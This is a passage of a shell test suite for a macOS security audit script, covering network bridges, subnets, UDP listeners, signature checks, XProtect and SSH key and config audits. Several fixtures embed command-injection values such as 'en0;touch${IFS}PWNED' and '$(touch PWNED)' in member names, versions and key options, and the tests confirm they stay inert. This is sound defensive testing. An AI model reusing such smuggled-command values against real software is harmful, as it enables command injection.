en2: flags=8963<UP,BROADCAST,SMART,RUNNING,PROMISC,SIMPLEX,MULTICAST> mtu 1500
	ether 2:0:5e:0:0:2
	status: inactive
en3: flags=8963<UP,BROADCAST,SMART,RUNNING,PROMISC,SIMPLEX,MULTICAST> mtu 1500
	ether 02:00:5e:00:00:03
	status: inactive
bridge0: flags=8863<UP,BROADCAST,SMART,RUNNING,SIMPLEX,MULTICAST> mtu 1500
	ether 02:00:5e:00:00:04
	Configuration:
		id 0:0:0:0:0:0 priority 0 hellotime 0 fwddelay 0
	member: en2 flags=3<LEARNING,DISCOVER>
	        ifmaxaddr 0 port 9 priority 0 path cost 0
	member: en3 flags=3<LEARNING,DISCOVER>
	        ifmaxaddr 0 port 10 priority 0 path cost 0
	status: inactive
EOF
printf '%s\n' 'Hardware Port: Ethernet' 'Device: en0' 'Ethernet Address: 02:00:5e:00:00:01' '' \
  'Hardware Port: Wi-Fi' 'Device: en1' 'Ethernet Address: 02:00:5e:00:00:05' '' \
  'Hardware Port: Thunderbolt 1' 'Device: en2' 'Ethernet Address: 2:0:5e:0:0:2' '' \
  'Hardware Port: Thunderbolt 2' 'Device: en3' 'Ethernet Address: 02:00:5e:00:00:03' '' \
  'Hardware Port: Thunderbolt Bridge' 'Device: bridge0' 'Ethernet Address: 02:00:5e:00:00:04' > "$N/nsu"
hw_ports < "$N/nsu" > "$N/hwp"
check "1.6 W1 bridge members" [ "$(bridge_members < "$N/ifc" | paste -sd, -)" = "bridge0 en2,bridge0 en3" ]
check "1.6 W2 hw_ports maps devices" grep -q $'^en2\tThunderbolt 1$' "$N/hwp"
check "1.6 W2 hw_ports prints no MAC address" not grep -qiE "Ethernet Address|$MACRE" "$N/hwp"
bj() { printf '%s\n' "$@" | tr '|' ' ' | bridge_judge "$N/hwp" "${NAT:-0}" | cut -f2 | paste -sd, -; }
check "1.6 W3 Thunderbolt members only" [ "$(bj 'bridge0|en2' 'bridge0|en3')" = thunderbolt ]
check "1.6 W4 Ethernet and Wi-Fi joined" [ "$(bj 'bridge1|en0' 'bridge1|en1')" = joined ]
check "1.6 W4 the members are named with their ports" [ -n "$(printf 'bridge1 en0\nbridge1 en1\n' | bridge_judge "$N/hwp" 0 | grep -F 'en0 (Ethernet), en1 (Wi-Fi)')" ]
check "1.6 W5 a member with no hardware port is joined" [ "$(bj 'bridge1|vlan0' 'bridge1|en2')" = joined ]
check "1.6 W6 bridge100 with Internet Sharing on" [ "$(NAT=1 bj 'bridge100|en0')" = sharing ]
check "1.6 W6 bridge100 with Internet Sharing off" [ "$(NAT=0 bj 'bridge100|en0')" = joined ]
check "1.6 W8 vmenet members only" [ "$(bj 'bridge100|vmenet0' 'bridge100|vmenet1')" = vm ]
printf '%s\n' 'Hardware Port: Thunderbolt Ethernet' 'Device: en7' 'Hardware Port: Thunderbolt Ethernet Slot 2' 'Device: en8' >> "$N/hwp.src"
hw_ports < "$N/hwp.src" >> "$N/hwp"
check "1.6 W9 two Thunderbolt Ethernet adapters are joined" [ "$(bj 'bridge2|en7' 'bridge2|en8')" = joined ]
check "1.6 W8 vmenet mixed with Ethernet" [ "$(bj 'bridge100|vmenet0' 'bridge100|en0')" = joined ]
# shellcheck disable=SC2016  # the member name holds literal shell text on purpose
( cd "$N" && printf 'bridge5: flags=1\n\tmember: en0;touch${IFS}PWNED flags=3\n' | bridge_members | bridge_judge "$N/hwp" 0 > "$N/w7" )
# shellcheck disable=SC2016  # a literal member name
check "1.6 W7 shell text in a member name runs nothing" [ ! -e "$N/PWNED" ]
# shellcheck disable=SC2016  # a literal member name
check "1.6 W7 shell text in a member name stays data" grep -qF 'en0;touch${IFS}PWNED' "$N/w7"

# X: interfaces and subnets.
check "1.6 X11 the Thunderbolt fixture gives one IPv4 subnet" [ "$(iface_subnets < "$N/ifc")" = $'en0\tIPv4\t192.0.2.0/24\tsubnet\t' ]
cat > "$N/vlan" <<'EOF'
en0: flags=8863<UP,BROADCAST,SMART,RUNNING,SIMPLEX,MULTICAST> mtu 1500
	ether 02:00:5e:00:00:01
	inet 198.51.100.40 netmask 0xffffff00 broadcast 198.51.100.255
vlan0: flags=8843<UP,BROADCAST,RUNNING,SIMPLEX,MULTICAST> mtu 1500
	ether 02:00:5e:00:00:01
	inet 203.0.113.40 netmask 0xffffff00 broadcast 203.0.113.255
	vlan: 22 parent interface: en0
en1: flags=8863<UP,BROADCAST,SMART,RUNNING,SIMPLEX,MULTICAST> mtu 1500
	ether 02:00:5e:00:00:05
	inet 192.0.2.40 netmask 0xffffff00 broadcast 192.0.2.255
	inet 192.0.2.41 netmask 0xffffff00 broadcast 192.0.2.255
	inet 10.20.30.40 netmask 0xfffff000 broadcast 10.20.31.255
	inet 169.254.10.20 netmask 0xffff0000 broadcast 169.254.255.255
	inet6 2001:db8:0:1:aaaa:bbbb:cccc:dddd prefixlen 64 autoconf secured
	inet6 2001:db8:0:1:1111:2222:3333:4444 prefixlen 64 autoconf temporary
	inet6 fd00:abcd:0:2::9 prefixlen 64
	inet6 fe80::1%en1 prefixlen 64 scopeid 0x5
utun4: flags=8051<UP,POINTOPOINT,RUNNING,MULTICAST> mtu 1280
	inet 100.64.0.5 --> 100.64.0.5 netmask 0xffffffff
en9: flags=8822<BROADCAST,SMART,SIMPLEX,MULTICAST> mtu 1500
	inet 192.0.2.99 netmask 0xffffff00 broadcast 192.0.2.255
EOF
iface_subnets < "$N/vlan" > "$N/xs"
check "1.6 X1 three VLAN subnets" [ "$(subnets_v4 < "$N/xs" | paste -sd, -)" = "198.51.100.0/24,203.0.113.0/24,192.0.2.0/24,10.20.16.0/20" ]
check "1.6 X1 the VLAN line carries its tag" grep -q $'^vlan0\tIPv4\t203.0.113.0/24\tsubnet\t22$' "$N/xs"
check "1.6 X2 a /20 mask converts" grep -q $'^en1\tIPv4\t10.20.16.0/20\t' "$N/xs"
check "1.6 X2 IPv6 prefixlen converts" grep -q $'^en1\tIPv6\t2001:db8:0:1::/64\tsubnet' "$N/xs"
check "1.6 X3 loopback and link-local are left out" not grep -qE '127\.0\.0\.1|169\.254|fe80|::1' "$N/xs"
check "1.6 X3 an interface with no other address does not appear" [ -z "$(iface_subnets < "$N/ifc" | grep -v '^en0')" ]
check "1.6 X4 no MAC address, ether, or bridge id" not grep -qiE "$MACRE|ether|id 0:" "$N/xs"
check "1.6 X5 two addresses on one subnet count once" [ "$(subnets_v4 < "$N/xs" | grep -c '^192\.0\.2\.0/24$')" -eq 1 ]
check "1.6 X5 one subnet gives no finding" [ -z "$(multi_judge 1 192.0.2.0/24 3 1 'SSH')" ]
check "1.6 X6 three subnets and a non-Apple TCP listener" [ "$(multi_judge 3 'a, b, c' 1 0 '')" = 'This Mac has addresses on 3 IPv4 subnets (a, b, c), and these services may answer on each of them unless a firewall blocks them: 1 non-Apple TCP listeners on all interfaces.' ]
check "1.6 X7 three subnets and no exposed service" [ -z "$(multi_judge 3 'a, b, c' 0 0 '')" ]
check "1.6 X8 a UDP-only listener counts" [ -n "$(multi_judge 2 'a, b' 0 1 '' | grep -F '1 non-Apple UDP listeners')" ]
check "1.6 X8 TCP and UDP are counted apart" [ -n "$(multi_judge 2 'a, b' 2 1 '' | grep -F '2 non-Apple TCP listeners on all interfaces; 1 non-Apple UDP listeners')" ]
check "1.6 X8 sharing services count, with the bind address caveat" [ -n "$(multi_judge 2 'a, b' 0 0 'SSH, Screen Sharing (VNC)' | grep -F 'sharing services SSH, Screen Sharing (VNC) (bind address not checked)')" ]
# shellcheck disable=SC2016  # literal lines of the script
check "1.6 X8 the caller passes the TCP and UDP counts" grep -qF 'MJ=$(multi_judge "$NSUB" "$SUBS" "$NWL" "$NWU" "$SHL")' macassay
# shellcheck disable=SC2016  # literal lines of the script
check "1.6 X8 kdc is not a sharing service" grep -qF '[ "$pt" = 88 ] || SHL="${SHL:+$SHL, }$nm"' macassay
check "1.6 X9 IPv6 prefixes do not count as subnets" [ "$(subnets_v4 < "$N/xs" | grep -c ':')" -eq 0 ]
check "1.6 X9 the IPv6 temporary address shares its /64" [ "$(grep -c $'\tIPv6\t2001:db8:0:1::/64\t' "$N/xs")" -eq 1 ]
check "1.6 X10 a VPN address is point-to-point and not counted" grep -q $'^utun4\tIPv4\t100.64.0.5/32\tpoint-to-point\t$' "$N/xs"
check "1.6 X10 not in the subnet count" not grep -q '100.64' <(subnets_v4 < "$N/xs")

# Y: UDP listeners.
cat > "$N/udpn" <<'EOF'
Active Internet connections (including servers)
Proto Recv-Q Send-Q  Local Address          Foreign Address        (state)      rxbytes      txbytes  rhiwat  shiwat    pid   epid state  options           gencnt    flags   flags1 usscnt rtncnt fltrflgs
udp4       0      0  *.5353                 *.*                         0            0  786896    9216  vendord:401    0 00000000 00000000 00000001 00000000 00000000 00000000 00000000 00000000
udp4       0      0  192.0.2.40.161         *.*                         0            0  786896    9216  snmpd:402    0 00000000 00000000 00000001 00000000 00000000 00000000 00000000 00000000
udp4       0      0  127.0.0.1.8125         *.*                         0            0  786896    9216  statsd:403    0 00000000 00000000 00000001 00000000 00000000 00000000 00000000 00000000
udp4       0      0  192.0.2.40.5000        198.51.100.9.53             0            0  786896    9216  client:404    0 00000000 00000000 00000001 00000000 00000000 00000000 00000000 00000000
udp4       0      0  *.*                    *.*                         0            0  786896    9216  app:405    0 00000000 00000000 00000001 00000000 00000000 00000000 00000000 00000000
udp4       0      0  *.52001                *.*                         0            0  786896    9216  app:406    0 00000000 00000000 00000001 00000000 00000000 00000000 00000000 00000000
EOF
check "1.6 Y1 netstat: kept and dropped sockets" [ "$(udp_from_netstat < "$N/udpn" | udp_keep 49152 | paste -sd, -)" = "*.5353 vendord:401,192.0.2.40.161 snmpd:402" ]
printf '%s\n' 'COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE NAME' \
  'vendord 401 root 5u IPv4 0x1 0t0 UDP *:5353' 'snmpd 402 root 6u IPv4 0x2 0t0 UDP 192.0.2.40:161' \
  'statsd 403 user 7u IPv4 0x3 0t0 UDP 127.0.0.1:8125' 'client 404 user 8u IPv4 0x4 0t0 UDP 192.0.2.40:5000->198.51.100.9:53' \
  'app 405 user 9u IPv4 0x5 0t0 UDP *:*' 'app 406 user 10u IPv6 0x6 0t0 UDP *:52001' 'six 407 user 11u IPv6 0x7 0t0 UDP [::1]:9000' > "$N/udpl"
check "1.6 Y2 lsof: kept and dropped sockets" [ "$(udp_from_lsof < "$N/udpl" | udp_keep 49152 | paste -sd, -)" = "*.5353 vendord:401,192.0.2.40.161 snmpd:402" ]
check "1.6 Y2 without the ephemeral start, high ports stay" [ -n "$(udp_from_lsof < "$N/udpl" | udp_keep '' | grep -F '*.52001')" ]
# shellcheck disable=SC1003  # the rule line ends in a literal backslash
check "1.6 Y5 gen_rules writes the UDP rule" grep -qxF '    /usr/sbin/lsof -nP -iUDP, \' "$T/f1"

# H: sig confirms Apple code without a Platform identifier by its certificate chain, never by the name alone.
printf 'x' > "$N/h"
# shellcheck disable=SC2329  # sig calls this stub in place of the real codesign
H1=$( codesign() { [ "$1" = --verify ] && { [ "$3" = "-R=anchor apple" ]; return; }; printf 'Executable=/t/x\nAuthority=macOS Software Signing\nAuthority=Apple Root CA\nTeamIdentifier=not set\n'; return 0; }; sig "$N/h" )
check "1.6 H1 macOS Software Signing with an Apple anchor reads Apple" [ "$H1" = Apple ]
# shellcheck disable=SC2329  # sig calls this stub in place of the real codesign
H2=$( codesign() { [ "$1" = --verify ] && return 1; printf 'Executable=/t/x\nAuthority=macOS Software Signing\nTeamIdentifier=not set\n'; return 0; }; sig "$N/h" )
check "1.6 H2 the name without an Apple anchor does not read Apple" [ "$H2" = "Team not set" ]
# shellcheck disable=SC2329  # sig calls this stub in place of the real codesign
H3=$( codesign() { [ "$1" = --verify ] && return 0; printf 'Executable=/t/Authority=Software Signing\nTeamIdentifier=ABCDE12345\n'; return 0; }; sig "$N/h" )
check "1.6 H3 a path that holds the Authority text does not read Apple" [ "$H3" = "Team ABCDE12345" ]
# shellcheck disable=SC2329  # sig calls this stub in place of the real codesign
H5=$( codesign() { [ "$1" = --verify ] && return 1; printf 'Executable=/t/x\nPlatform identifier=1\nTeamIdentifier=ABCDE12345\n'; return 0; }; sig "$N/h" )
check "1.6 H5 a Platform identifier line without an Apple anchor does not read Apple" [ "$H5" = "Team ABCDE12345" ]
P5=$(printf '%s/h5\nPlatform identifier=1' "$N"); printf 'x' > "$P5"
# The stub echoes the path as codesign does, so the newline in the name makes a whole Platform identifier line.
# shellcheck disable=SC2329  # sig calls this stub in place of the real codesign
H6=$( codesign() { [ "$1" = --verify ] && return 1; printf 'Executable=%s\nTeamIdentifier=ABCDE12345\n' "$2"; return 0; }; sig "$P5" )
check "1.6 H6 a newline and Platform identifier in a file name do not read Apple" [ "$H6" = "Team ABCDE12345" ]
RPD=/Library/Apple/System/Library/PrivateFrameworks/RemotePairing.framework/Versions/A/XPCServices/remotepairingd.xpc/Contents/MacOS/remotepairingd
[ -f "$RPD" ] && check "1.6 H4 remotepairingd reads Apple on this Mac" [ "$(sig "$RPD")" = Apple ]

# T: remote mode sends the script compressed; untested macOS versions are named.
check "1.6 T1 26.0 is tested" macos_tested 26.0
check "1.6 T1 27.2.1 is tested" macos_tested 27.2.1
check "1.6 T1 10.14.3 is not tested" not macos_tested 10.14.3
check "1.6 T1 an empty version is not tested" not macos_tested ""
check "1.6 T1 a version with text is not tested" not macos_tested "x26.1"
# shellcheck disable=SC2016  # a literal line of the script
check "1.6 T2 remote mode decompresses on the remote side" grep -qF '/usr/bin/base64 -D | /usr/bin/gunzip)\" macassay"' macassay
check "1.6 T2 the compressed script fits the 10.14 limit with room" [ "$(/usr/bin/gzip -9c < macassay | /usr/bin/base64 | tr -d '\n' | wc -c)" -lt 200000 ]

# Version 1.7 cases (dev/features/checks-1.7-tests.md). Fixtures live in $E; check names start with "1.7 ".
E="$T/v17"; mkdir -p "$E"
# e17 NAME FUNCTION ARGS...: runs FUNCTION in a subshell with fresh BODY, FIND, SKIPS, and TMP under $E/NAME.
e17() { local d="$E/$1"; shift; mkdir -p "$d/tmp"; : > "$d/body"; : > "$d/find"; : > "$d/skips"
  ( BODY="$d/body"; FIND="$d/find"; SKIPS="$d/skips"; TMP="$d/tmp"; SECT_N=1; "$@" ); }

# U: supported macOS release.
check "1.7 U1 27, 26, and 15 are supported" [ "$(macos_supported 27)$(macos_supported 26)$(macos_supported 15)" = supportedsupportedsupported ]
check "1.7 U1 14 and 11 are unsupported" [ "$(macos_supported 14)$(macos_supported 11)" = unsupportedunsupported ]
check "1.7 U1 28 is newer than the list" [ "$(macos_supported 28)" = newer ]
( cd "$E" && for v in "" abc 27a '$(touch PWNED)'; do macos_supported "$v"; done ) > "$E/u2" 2>&1
check "1.7 U2 empty or non-numeric majors are unknown, with no shell error" [ "$(paste -sd, - < "$E/u2")" = unknown,unknown,unknown,unknown ]
check "1.7 U2 no PWNED file" [ ! -e "$E/PWNED" ]
check "1.7 U3 the text names the list date and the list" [ "$(macos_support_text 14)" = "macOS 14 is not among the releases that get security updates (macAssay list of 2026-12: 27, 26, 15)." ]
# X: XProtect scans.
xp() { printf 'XProtect launch scans: %s\nXProtect background scans: %s\n' "$1" "$2"; }
check "1.7 X1 both enabled gives two lines" [ "$(xp enabled enabled | xprotect_scans | paste -sd, -)" = $'launch\tenabled,background\tenabled' ]
( xprotect() { xp enabled enabled; }; e17 x1 xprotect_report )
check "1.7 X1 both enabled gives no finding" [ ! -s "$E/x1/find" ]
( xprotect() { xp disabled enabled; }; e17 x2 xprotect_report )
check "1.7 X2 launch off names launch only" [ "$(cut -f2,4 "$E/x2/find")" = $'MA-UPDATES-013\tXProtect launch scans are not enabled.' ]
( xprotect() { xp disabled disabled; }; e17 x3 xprotect_report )
check "1.7 X3 both off gives one finding naming both" [ "$(cut -f4 "$E/x3/find")" = "XProtect launch and background scans are not enabled." ]
( xprotect() { echo "XProtect version 5300"; }; e17 x4a xprotect_report )
( xprotect() { return 1; }; e17 x4b xprotect_report )
check "1.7 X4 neither line records a skip" [ "$(cut -f2,4 "$E/x4a/skips")" = $'XProtect scans\tMA-UPDATES-013' ]
check "1.7 X4 a failed command records a skip" [ "$(cut -f2 "$E/x4b/skips")" = "XProtect scans" ]
check "1.7 X4 the line reads unreadable" grep -q '^- XProtect scans: unreadable (' "$E/x4b/body"
( xprotect() { xp paused enabled; }; e17 x5 xprotect_report )
check "1.7 X5 an unknown word is printed" grep -qx -- '- XProtect launch scans: paused' "$E/x5/body"
check "1.7 X5 an unknown word fires the finding" grep -q $'\tMA-UPDATES-013\t' "$E/x5/find"

# The SSH keys for the O and K cases are made once; OpenSSH 10.5 cannot make DSA keys.
EK="$E/keys"; mkdir -p "$EK"
ssh-keygen -q -t rsa -b 3072 -N '' -C SECRET_K1 -f "$EK/id_rsa3072"
ssh-keygen -q -t rsa -b 1024 -N '' -C SECRET_K2 -f "$EK/id_rsa1024"
ssh-keygen -q -t ecdsa -b 256 -N '' -C SECRET_K3 -f "$EK/id_ecdsa"
ssh-keygen -q -t ed25519 -N '' -C SECRET_K4 -f "$EK/id_ed25519"
# O: authorized_keys option names.
EDK=AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl
printf '%s\n' "command=\"echo a, b\",from=\"10.0.0.1\",no-pty ssh-ed25519 $EDK SECRET_O1" > "$E/o1"
check "1.7 O1 option names with the key type" [ "$(ak_options < "$E/o1")" = "ssh-ed25519: command, from, no-pty" ]
check "1.7 O1 no value or comment" [ -z "$(ak_options < "$E/o1" | grep -E 'echo|10\.0\.0\.1|SECRET')" ]
printf '%s\n' "ssh-ed25519 $EDK c" "ssh-ed25519-cert-v01@openssh.com $EDK c" > "$E/o2"
check "1.7 O2 a key line or certificate line without options gives nothing" [ -z "$(ak_options < "$E/o2")" ]
printf '%s\n' "restrict ecdsa-sha2-nistp256 $EDK c" "cert-authority ssh-rsa $EDK c" > "$E/o3"
check "1.7 O3 single options" [ "$(ak_options < "$E/o3" | paste -sd'|' -)" = "ecdsa-sha2-nistp256: restrict|ssh-rsa: cert-authority" ]
printf '%s\n' "command=\"a \\\"b, c\\\"\",no-pty ssh-ed25519 $EDK c" > "$E/o4"
check "1.7 O4 an escaped quote and a comma inside a value" [ "$(ak_options < "$E/o4")" = "ssh-ed25519: command, no-pty" ]
printf '%s\n' "# from=\"x\" ssh-ed25519 $EDK c" "" "   ssh-ed25519 $EDK c" > "$E/o5"
check "1.7 O5 comments, blank lines, and leading spaces" [ -z "$(ak_options < "$E/o5")" ]
printf '%s\n' "no-pty,x\`y\`|\$(touch\${IFS}PWNED)=v ssh-ed25519 $EDK c" > "$E/o6"
( cd "$E" && ak_options < "$E/o6" > "$E/o6.out" )
check "1.7 O6 a hostile option name prints as ?" [ "$(cat "$E/o6.out")" = "ssh-ed25519: no-pty, ?" ]
check "1.7 O6 no PWNED file" [ ! -e "$E/PWNED" ]
e17 o6b block "SSH authorized_keys options (key type, option names)" < "$E/o6.out"
check "1.7 O6 the block keeps it inside one code block" [ "$(grep -c '^```' "$E/o6b/body")" -eq 2 ]
{ cat "$EK/id_ed25519"; echo "please add my key to this server, thanks"; } > "$E/o7"
check "1.7 O7 a pasted private key and a free-text line print nothing" [ -z "$(ak_options < "$E/o7")" ]
printf '%s\n' "environment=API_KEY=abc,tokSECRET9 ssh-ed25519 $EDK c" "command=\"a\"b,tok2SECRET ssh-ed25519 $EDK c" \
  "no-pty,command=\"a\"b,from=\"10.0.0.1\",tok3SECRET ssh-ed25519 $EDK c" \
  "a\\\"b\",SECRET1,c\\\"\" ssh-ed25519 $EDK c" "no-pty,x\\\"y\",SECRET2,z\\\"\" ssh-ed25519 $EDK c" > "$E/o8"
ak_options < "$E/o8" > "$E/o8.out"
check "1.7 O8 a bad value or a quote in a name position prints ? and stops the names" [ "$(paste -sd'|' - < "$E/o8.out")" = "ssh-ed25519: ?|ssh-ed25519: ?|ssh-ed25519: no-pty, ?|ssh-ed25519: ?|ssh-ed25519: no-pty, ?" ]
check "1.7 O8 no text after the bad value reaches the output" [ -z "$(grep -E 'SECRET|10\.0\.0\.1' "$E/o8.out")" ]
check "1.7 O8 the escaped-quote lines print one line each" [ "$(grep -c . "$E/o8.out")" -eq 5 ]
# O9: the word after the options must be exactly an OpenSSH key type, so an API key never prints as the type.
printf '%s\n' "OPENAI_API_KEY: sk-proj-SECRET4" "ANTHROPIC_API_KEY=x sk-ant-api03-SECRET5" "a\\\"b\" sk-ant-SECRET3\" ssh-ed25519 $EDK c" \
  "no-pty ssh-SECRET6 $EDK" "from=\"a\" ecdsa-sha2-SECRETI $EDK" > "$E/o9"
check "1.7 O9 a word that only starts like a key type prints nothing, and no SECRET text" [ -z "$(ak_options < "$E/o9")" ]
O9T="ssh-ed25519 ssh-rsa ssh-dss ecdsa-sha2-nistp256 ecdsa-sha2-nistp384 ecdsa-sha2-nistp521 sk-ssh-ed25519@openssh.com sk-ecdsa-sha2-nistp256@openssh.com
ssh-ed25519-cert-v01@openssh.com ssh-rsa-cert-v01@openssh.com ssh-dss-cert-v01@openssh.com ecdsa-sha2-nistp256-cert-v01@openssh.com
ecdsa-sha2-nistp384-cert-v01@openssh.com ecdsa-sha2-nistp521-cert-v01@openssh.com sk-ssh-ed25519-cert-v01@openssh.com
sk-ecdsa-sha2-nistp256-cert-v01@openssh.com ssh-mldsa44-ed25519@openssh.com ssh-mldsa44-ed25519-cert-v01@openssh.com"
o9_after() { local t n=0; for t in $O9T; do [ "$(printf 'no-pty %s %s c\n' "$t" "$EDK" | ak_options)" = "$t: no-pty" ] && n=$((n + 1)); done; echo "$n"; }
o9_first() { local t; for t in $O9T; do printf '%s ssh-ed25519 %s c\n' "$t" "$EDK"; done | ak_options; }
o9_near() { local t; for t in ssh-ed25519x ssh-rsa-cert-v01@openssh.com.x sk-ssh-ed25519 ecdsa-sha2-nistp999 ssh-; do printf 'no-pty %s %s c\n' "$t" "$EDK"; done | ak_options; }
check "1.7 O9 each of the eighteen OpenSSH key types is accepted after the options" [ "$(o9_after)" -eq 18 ]
check "1.7 O9 a line that starts with a key type has no options, even when the next word is a key type" [ -z "$(o9_first)" ]
check "1.7 O9 an ML-DSA hybrid key prints with its options" [ "$(printf 'no-pty ssh-mldsa44-ed25519@openssh.com %s c\n' "$EDK" | ak_options)" = "ssh-mldsa44-ed25519@openssh.com: no-pty" ]
check "1.7 O9 a near miss of a key type prints nothing" [ -z "$(o9_near)" ]
# O10: an option name prints only when it is one of sshd's authorized_keys options.
printf '%s\n' "sk-proj-SECRETA ssh-ed25519 $EDK c" "ssh-SECRETB ssh-ed25519 $EDK c" "sk-ant-api03-SECRETC,no-pty ssh-ed25519 $EDK c" \
  "no-pty,sk-proj-SECRETD ssh-ed25519 $EDK" "ecdsa-sha2-SECRETE ssh-rsa $EDK c" > "$E/o10"
ak_options < "$E/o10" > "$E/o10.out"
check "1.7 O10 a token before a key type prints ? in its name position" [ "$(paste -sd'|' - < "$E/o10.out")" = "ssh-ed25519: ?|ssh-ed25519: ?|ssh-ed25519: ?, no-pty|ssh-ed25519: no-pty, ?|ssh-rsa: ?" ]
check "1.7 O10 no SECRET text" [ -z "$(grep SECRET "$E/o10.out")" ]
O10N="agent-forwarding cert-authority command environment expiry-time from no-agent-forwarding no-port-forwarding no-pty no-touch-required no-user-rc
no-X11-forwarding permitlisten permitopen port-forwarding principals pty restrict tunnel user-rc verify-required X11-forwarding"
o10_names() { local n c=0; for n in $O10N; do [ "$(printf '%s ssh-ed25519 %s c\n' "$n" "$EDK" | ak_options)" = "ssh-ed25519: $n" ] && c=$((c + 1)); done; echo "$c"; }
check "1.7 O10 each of the 22 sshd option names prints" [ "$(o10_names)" -eq 22 ]
check "1.7 O10 names compare without case and print in the spelling of the list" [ "$(printf 'NO-PTY,From,x11-forwarding,NO-X11-FORWARDING ssh-ed25519 %s c\n' "$EDK" | ak_options)" = "ssh-ed25519: no-pty, from, X11-forwarding, no-X11-forwarding" ]
# K: non-Ed25519 and weak SSH keys.
printf '%s\t%s\t%s\n' a 2048 '(RSA)' b 2047 '(RSA)' c 256 '(ECDSA)' d 256 '(ED25519)' e 256 '(ED25519-SK)' f 256 '(ECDSA-SK)' g 1024 '(DSA)' > "$E/k1"
key_findings pub < "$E/k1" > "$E/k1.out"
check "1.7 K1 one LOW row names RSA 2048 and ECDSA" [ "$(grep $'^MA-CREDENTIALS-010\tLOW\t' "$E/k1.out" | cut -f3)" = "2 SSH keys are RSA or ECDSA, not Ed25519: a (RSA 2048), c (ECDSA 256)." ]
check "1.7 K1 one MEDIUM row names RSA 2047 and DSA" [ "$(grep $'^MA-CREDENTIALS-005\tMEDIUM\t' "$E/k1.out" | cut -f3)" = "Weak SSH keys (DSA, or RSA under 2048 bits): b,g" ]
check "1.7 K1 two rows only" [ "$(grep -c . "$E/k1.out")" -eq 2 ]
printf 'x\t2k\t(RSA)\n' | key_findings pub > "$E/k2.out" 2>&1
check "1.7 K2 a non-numeric bit count is weak, with no shell error" [ "$(cat "$E/k2.out")" = $'MA-CREDENTIALS-005\tMEDIUM\tWeak SSH keys (DSA, or RSA under 2048 bits): x' ]
for f in "$EK"/*.pub; do ssh_pub_summary "$f"; done > "$E/k3"
key_findings pub < "$E/k3" > "$E/k3.out"
check "1.7 K3 LOW names the RSA 3072 and ECDSA files" [ "$(grep '^MA-CREDENTIALS-010' "$E/k3.out" | cut -f3)" = "2 SSH keys are RSA or ECDSA, not Ed25519: id_ecdsa.pub (ECDSA 256), id_rsa3072.pub (RSA 3072)." ]
check "1.7 K3 MEDIUM matches the old inline text" [ "$(grep '^MA-CREDENTIALS-005' "$E/k3.out" | cut -f3)" = "Weak SSH keys (DSA, or RSA under 2048 bits): $(awk -F'\t' '$3 == "(DSA)" || ($3 == "(RSA)" && $2 < 2048) {print $1}' "$E/k3" | paste -sd, -)" ]
SKL="sk-ssh-ed25519@openssh.com AAAAGnNrLXNzaC1lZDI1NTE5QG9wZW5zc2guY29tAAAAIAcHBwcHBwcHBwcHBwcHBwcHBwcHBwcHBwcHBwcHBwcHAAAABHNzaDo= SECRET_K5"
{ printf 'command="echo a, b",no-pty '; cat "$EK/id_ed25519.pub"; cat "$EK/id_rsa3072.pub" "$EK/id_rsa1024.pub" "$EK/id_ecdsa.pub"; echo "$SKL"; } > "$E/k4"
ssh-keygen -l -f "$E/k4" 2>/dev/null | keygen_rows - | key_findings authorized_keys > "$E/k4.out"
check "1.7 K4 LOW counts one RSA and one ECDSA key" [ "$(grep '^MA-CREDENTIALS-010' "$E/k4.out" | cut -f3)" = "authorized_keys holds SSH keys that are not Ed25519: 1 RSA, 1 ECDSA." ]
check "1.7 K4 MEDIUM counts the RSA 1024 key" [ "$(grep '^MA-CREDENTIALS-005' "$E/k4.out" | cut -f3)" = "authorized_keys holds weak SSH keys (DSA, or RSA under 2048 bits): 1 RSA." ]
check "1.7 K4 no key comment in either text" hasnt "$E/k4.out" SECRET
printf '3072 SHA256:abc alice@laptop (RSA)\n' | keygen_rows - | key_findings "authorized_keys of alice" > "$E/k5.out"
check "1.7 K5 one LOW row naming alice" [ "$(cut -f1,3 "$E/k5.out")" = $'MA-CREDENTIALS-010\tauthorized_keys of alice holds SSH keys that are not Ed25519: 1 RSA.' ]

# S: SSH server file modes.
check "1.7 S1 a good host key and config give nothing" [ -z "$(ssh_mode_judge /etc/ssh/ssh_host_ed25519_key root:wheel -rw-------)$(ssh_mode_judge /etc/ssh/sshd_config root:wheel -rw-r--r--)" ]
check "1.7 S2 a host key that others can read" [ "$(ssh_mode_judge /etc/ssh/ssh_host_ed25519_key root:wheel -rw-r--r--)" = HIGH ]
check "1.7 S2 a host key owned by alice" [ "$(ssh_mode_judge /etc/ssh/ssh_host_rsa_key alice:staff -rw-------)" = HIGH ]
check "1.7 S3 a config file writable by everyone" [ "$(ssh_mode_judge /etc/ssh/sshd_config root:wheel -rw-rw-rw-)" = HIGH ]
check "1.7 S3 a config file owned by alice" [ "$(ssh_mode_judge /etc/ssh/sshd_config alice:wheel -rw-r--r--)" = HIGH ]
check "1.7 S3 group write for staff" [ "$(ssh_mode_judge /etc/ssh/sshd_config.d/100-macos.conf root:staff -rw-rw-r--)" = HIGH ]
check "1.7 S3 group write for wheel" [ -z "$(ssh_mode_judge /etc/ssh/sshd_config root:wheel -rw-rw-r--)" ]
check "1.7 S4 the drop-in folder writable by everyone" [ "$(ssh_mode_judge /etc/ssh/sshd_config.d root:wheel drwxrwxrwx)" = HIGH ]
ES="$E/etc_ssh"; mkdir -p "$ES/sshd_config.d"
: > "$ES/real"; chmod 666 "$ES/real"; ln -s "$ES/real" "$ES/sshd_config"
: > "$ES/ssh_host_ed25519_key"; : > "$ES/ssh_host_ed25519_key.pub"
: > "$ES/crypto.conf"
: > "$ES/sshd_config.d/$(printf 'a\nb.conf')"
ssh_file_modes "$ES" > "$E/s5"
check "1.7 S5 no .pub file" hasnt "$E/s5" ".pub"
check "1.7 S5 a linked config file shows its target's mode" [ "$(awk -F'\t' '$3 ~ /\/sshd_config$/ {print substr($2, index($2, " ") + 1)}' "$E/s5")" = "-rw-rw-rw-" ]
check "1.7 S5 five files, one line each" [ "$(grep -c . "$E/s5")" -eq 5 ]
check "1.7 S5 crypto.conf is judged" grep -q '/crypto\.conf$' "$E/s5"
check "1.7 S5 a name with a newline stays on one line" grep -q $'sshd_config.d/a b.conf$' "$E/s5"
( stat() { case "$*" in *ssh_host_*) return 1 ;; esac; command stat "$@"; }; e17 s6 ssh_modes_report "$ES" )
check "1.7 S6 a failed stat reads unreadable" grep -q 'unreadable (stat failed)  .*ssh_host_ed25519_key' "$E/s6/body"
